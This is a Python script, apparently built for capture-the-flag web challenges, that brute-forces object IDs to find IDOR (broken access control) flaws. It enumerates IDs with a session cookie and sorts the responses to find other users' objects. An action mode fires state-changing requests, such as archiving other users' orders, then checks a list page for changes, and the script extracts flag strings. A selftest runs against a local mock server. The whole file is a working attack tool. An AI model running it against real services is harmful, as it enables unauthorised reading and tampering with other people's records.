#!/usr/bin/env python3
"""objid_fuzz —— 对象 ID 越权分诊器:先学"属主语义",再扫,再看"后果是否在别处"。

定位:凡是 URL/表单里出现"看起来像 ID 的数字",正确的第一步不是盲扫,
而是**先搞清楚三种响应各代表什么**。真实题里同一个 404/401/200 空页
含义完全不同,判错就会把"存在但不属于我"当成"不存在"而漏掉:

  自己的对象      → 200 + 正文(要拿它当 MINE 基线)
  不存在          → 404 / 200 空壳(ABSENT 基线)
  存在但非我的    → 401/403,或 200 但正文不同(EXISTS_OTHER ← 真正的目标)
  "后果在别处"    → 动作接口不返回内容,只改另一处状态(归档后列表少一条,
                    所以必须在 --observe 页面二次观测)

本工具把这套语义固化成默认流程:
  1) 用 --known(自己的 ID)与一个远偏移 ID 学基线;
  2) 扫 [known-span, known+span],把每个 ID 归入 MINE/ABSENT/EXISTS_OTHER;
  3) --action-url 模式:对 EXISTS_OTHER 逐个执行动作,再取 --observe 页面
     与基线 diff,报出"状态被改了"的 ID(并抓 flag);
  4) grid 子命令做粗网格扫(步长),找同命名空间里的兄弟 ID。

用法:
  objid_fuzz.py probe --url 'http://h/order/{id}/receipt' --known 300123 --span 900
  objid_fuzz.py probe --url 'http://h/order/{id}/receipt' --known 300123 --span 900 \\
        --cookie 'session=abc' --flag-regex 'flag\\{[^}]*\\}'
  objid_fuzz.py probe --url 'http://h/order/{id}/archive' --known 300123 --span 900 \\
        --cookie 'session=abc' --observe 'http://h/orders_archive' --action
  objid_fuzz.py grid  --url 'http://h/order/{id}/receipt' --lo 1 --hi 1000000 --step 997 \\
        --known 300123

退出码:0=找到 EXISTS_OTHER(或 observe 有变化);1=只有 MINE/ABSENT;2=连通/参数问题。
"""
import argparse
import concurrent.futures
import hashlib
import re
import sys
import urllib.error
import urllib.request

UA = "Mozilla/5.0 (objid_fuzz)"
ABSENT_PROBE_OFFSET = 1000003  # 远偏移:几乎必然不存在,用来学 ABSENT 基线


def http(cfg, url, timeout=8):
    headers = {"User-Agent": UA}
    if cfg.cookie:
        headers["Cookie"] = cfg.cookie
    req = urllib.request.Request(url, headers=headers)
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        body = r.read()
        return r.status, body
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:  # noqa: BLE001
        return -1, f"__ERR__ {type(e).__name__}".encode()


def sig(status, body):
    return (status, len(body), hashlib.sha1(body[:4096]).hexdigest()[:10])


def short(b, n=70):
    try:
        t = b.decode("utf-8", "replace")
    except Exception:  # noqa: BLE001
        return ""
    t = re.sub(r"\s+", " ", t).strip()
    return t[:n]


def learn_baselines(cfg):
    """返回 (mine_sig, absent_sig, mine_body)。"""
    tpl = getattr(cfg, "probe_url", None) or cfg.url
    mine_st, mine_body = http(cfg, tpl.replace("{id}", str(cfg.known)))
    mine = sig(mine_st, mine_body)
    absent = None
    for off in (ABSENT_PROBE_OFFSET, -ABSENT_PROBE_OFFSET, 1):
        probe_id = cfg.known + off
        if probe_id <= 0:
            continue
        st, b = http(cfg, tpl.replace("{id}", str(probe_id)))
        s = sig(st, b)
        if s != mine:
            absent = s
            break
    return mine, absent, mine_body


def classify(cfg, oid, mine, absent):
    tpl = getattr(cfg, "probe_url", None) or cfg.url
    st, b = http(cfg, tpl.replace("{id}", str(oid)))
    s = sig(st, b)
    if s == mine:
        return oid, "MINE", st, b
    if st in (401, 403):
        return oid, "EXISTS_OTHER", st, b
    if s == absent:
        return oid, "ABSENT", st, b
    if st == mine[0] and b:
        # 200 但正文不是我那份:可能是别人的对象(读得到=越权),也可能只是内容差异。
        # 判为候选,交给人工/后续 diff 定性。
        return oid, "ACCESSIBLE_OTHER", st, b
    if st != -1 and (absent is None or st != absent[0]):
        return oid, "EXISTS_OTHER", st, b
    return oid, "ABSENT", st, b


def cmd_probe(cfg):
    if "{id}" not in cfg.url:
        print("[-] --url 必须含 {id} 占位", file=sys.stderr)
        return 2
    mine, absent, mine_body = learn_baselines(cfg)
    # 动作模式下,若分类用的就是动作 URL,扫描本身就会触发副作用。
    # 处置:扫描前后各取一次 observe,把"扫描造成的变化"单独报出来,
    # 动作归属从扫描后的基线算起;更干净的做法是给 --probe-url 指向只读端点。
    pre_obs = sig(*http(cfg, cfg.observe)) if (cfg.action and cfg.observe) else None
    print(f"== 基线  我的: {mine}  ({short(mine_body, 50)})")
    print(f"          不存在: {absent}")
    if pre_obs:
        print(f"          observe: {pre_obs}(扫描前取)")
        if cfg.action and not getattr(cfg, "probe_url", None):
            print("    [!] 未给 --probe-url:分类端点=动作端点,扫描本身可能触发副作用。")
            print("        建议把 --probe-url 指向只读端点(如详情/回执),否则归属可能错。")
    print(f"== 扫描 [{cfg.known - cfg.span}, {cfg.known + cfg.span}]  线程={cfg.threads}")
    ids = [i for i in range(cfg.known - cfg.span, cfg.known + cfg.span + 1) if i > 0]
    hits, counts = [], {}
    with concurrent.futures.ThreadPoolExecutor(cfg.threads) as ex:
        for oid, cls, st, b in ex.map(lambda i: classify(cfg, i, mine, absent), ids):
            counts[cls] = counts.get(cls, 0) + 1
            if cls in ("EXISTS_OTHER", "ACCESSIBLE_OTHER"):
                hits.append((oid, cls, st, b))
    print(f"== 分类: {counts}")
    base_obs = pre_obs
    if pre_obs:
        post_obs = sig(*http(cfg, cfg.observe))
        if post_obs != pre_obs:
            print(f"    [!] 扫描期间 observe 已变化 {pre_obs} → {post_obs}:")
            print("        说明分类端点有副作用;动作归属从扫描后基线算起。")
            base_obs = post_obs
    if not hits:
        print("[-] 区间内无 EXISTS_OTHER / ACCESSIBLE_OTHER。")
        if absent is None:
            print("    [!] 没能学到 ABSENT 基线(所有探针都与我的一致):")
            print("        该端点可能对任意 ID 都回同一页面 → 换 --known 或改用 grid 找兄弟 ID。")
        print("    建议:objid_fuzz.py grid --url ... --lo 1 --hi 1000000 --step 997 --known <id>")
        return 1
    hits.sort()
    print(f"\n[+] 候选 {len(hits)} 个:")
    for oid, cls, st, b in hits[:40]:
        fl = re.findall(cfg.flag_regex, b.decode("utf-8", "replace")) if cfg.flag_regex else []
        tag = f"  FLAG={fl[0]}" if fl else ""
        print(f"    id={oid:<8} {cls:17s} HTTP {st:<4} {short(b, 50)}{tag}")
    if len(hits) > 40:
        print(f"    ... 其余 {len(hits) - 40} 个略")
    # 动作模式:执行动作,再观测"后果在别处"
    if cfg.action and cfg.observe:
        print(f"\n== 动作+二次观测  observe 基线 {base_obs}")
        changed = []
        for oid, cls, st, b in hits:
            if len(changed) >= cfg.action_limit:
                break
            aurl = cfg.url.replace("{id}", str(oid))
            st2, b2 = http(cfg, aurl)
            obs = sig(*http(cfg, cfg.observe))
            if obs != base_obs:
                changed.append((oid, st2, obs))
                print(f"    id={oid} 动作 HTTP {st2} → observe 变化 {obs}")
                base_obs = obs  # 每次变化后重设基线,继续找下一个
        if not changed:
            print("    [-] 无 observe 变化。该题的后果可能不在这个页面(试 --observe 换列表页/详情页)。")
        else:
            print(f"[+] {len(changed)} 个 ID 的动作改变了别处状态")
    return 0


def cmd_grid(cfg):
    mine, absent, _ = learn_baselines(cfg)
    step = cfg.step
    print(f"== 粗网格 lo={cfg.lo} hi={cfg.hi} step={step}(命中后自动细扫 ±{step})")
    found = []
    oid = cfg.lo
    while oid <= cfg.hi:
        st, b = http(cfg, cfg.url.replace("{id}", str(oid)))
        s = sig(st, b)
        if s != absent and s != mine and st != -1:
            print(f"    ... 命中 {oid} HTTP {st} {short(b, 50)}")
            lo, hi = max(1, oid - step), oid + step
            for j in range(lo, hi + 1):
                r_oid, cls, r_st, r_b = classify(cfg, j, mine, absent)
                if cls == "EXISTS_OTHER":
                    found.append((r_oid, r_st, r_b))
                    print(f"      细扫 EXISTS_OTHER id={r_oid} HTTP {r_st} {short(r_b, 50)}")
        oid += step
    print(f"[{'ok' if found else '-'}] 共 {len(found)} 个 EXISTS_OTHER")
    return 0 if found else 1


# ---------------- selftest ----------------
def selftest():
    import threading
    from http.server import BaseHTTPRequestHandler, HTTPServer

    state = {"archived": set()}

    class H(BaseHTTPRequestHandler):
        def do_GET(self):
            p = self.path.split("?")[0]
            m = re.match(r"^/order/(\d+)/(receipt|archive)$", p)
            if m:
                oid = int(m.group(1))
                verb = m.group(2)
                if 100 <= oid <= 109:  # 别人的
                    body, code = b"forbidden: not your order", 401
                elif 200 <= oid <= 209:  # 我的
                    body, code = b"my order " + str(oid).encode(), 200
                else:
                    body, code = b"not found", 404
                if verb == "archive" and oid == 105:
                    state["archived"].add(oid)
                    body, code = b"archived", 200
            elif p == "/list":
                body = ("archived:" + ",".join(map(str, sorted(state["archived"])))).encode()
                code = 200
            else:
                body, code = b"home", 200
            self.send_response(code)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *a):
            pass

    srv = HTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{port}"
    ns = argparse.Namespace(url=base + "/order/{id}/receipt", probe_url=None, known=200,
                            span=120, threads=16, cookie="", flag_regex=None,
                            action=False, observe=None, action_limit=10,
                            lo=1, hi=400, step=97)
    mine, absent, _ = learn_baselines(ns)
    ok_base = mine[0] == 200 and absent[0] == 404
    hits = []
    for i in range(80, 221):
        _, cls, st, _ = classify(ns, i, mine, absent)
        if cls == "EXISTS_OTHER":
            hits.append(i)
    ok_scan = sorted(hits) == list(range(100, 110))
    # ACCESSIBLE_OTHER:200 但正文不同(别人的对象也读得到)
    acc = []
    for i in range(201, 210):
        _, cls, st, _ = classify(ns, i, mine, absent)
        if cls == "ACCESSIBLE_OTHER":
            acc.append(i)
    ok_acc = len(acc) == 9
    print(f"[{'PASS' if ok_base else 'FAIL'}] 基线学习: mine={mine} absent={absent}")
    print(f"[{'PASS' if ok_scan else 'FAIL'}] 存在性分类: 找到 {len(hits)} 个 EXISTS_OTHER "
          f"(期望 100-109);可读候选 {len(acc)} 个 ACCESSIBLE_OTHER(期望 9)")
    # 动作+二次观测
    ns2 = argparse.Namespace(**vars(ns))
    ns2.url = base + "/order/{id}/archive"
    ns2.probe_url = base + "/order/{id}/receipt"
    ns2.action = True
    ns2.observe = base + "/list"
    ns2.span = 120
    rc = cmd_probe(ns2)
    ok_obs = rc == 0 and 105 in state["archived"]
    print(f"[{'PASS' if ok_obs else 'FAIL'}] 动作后二次观测: archived={sorted(state['archived'])}")
    srv.shutdown()
    checks = (ok_base, ok_scan, ok_acc, ok_obs)
    fails = sum(x is False for x in checks)
    print(f"\nselftest {'OK' if fails == 0 else 'FAILED'} ({len(checks) - fails}/{len(checks)})")
    return 0 if fails == 0 else 1


def main():
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="对象 ID 越权分诊")
    sub = ap.add_subparsers(dest="cmd")

    def common(sp):
        sp.add_argument("--url", required=True, help="含 {id} 占位")
        sp.add_argument("--known", type=int, required=True, help="自己的对象 ID")
        sp.add_argument("--probe-url", default=None,
                        help="只读分类端点(含 {id});动作模式下强烈建议指定")
        sp.add_argument("--cookie", default="")
        sp.add_argument("--flag-regex", default=r"flag\{[^}]*\}")
        sp.add_argument("--threads", type=int, default=20)
        sp.add_argument("--observe", default=None, help="动作副作用页面(列表页)")
        sp.add_argument("--action", action="store_true", help="对命中 ID 执行动作")
        sp.add_argument("--action-limit", type=int, default=10)

    p1 = sub.add_parser("probe")
    common(p1)
    p1.add_argument("--span", type=int, default=500)
    p2 = sub.add_parser("grid")
    common(p2)
    p2.add_argument("--lo", type=int, default=1)
    p2.add_argument("--hi", type=int, default=1000000)
    p2.add_argument("--step", type=int, default=997)
    a = ap.parse_args()
    if not a.cmd:
        ap.print_help()
        return 2
    return cmd_probe(a) if a.cmd == "probe" else cmd_grid(a)


if __name__ == "__main__":
    sys.exit(main())
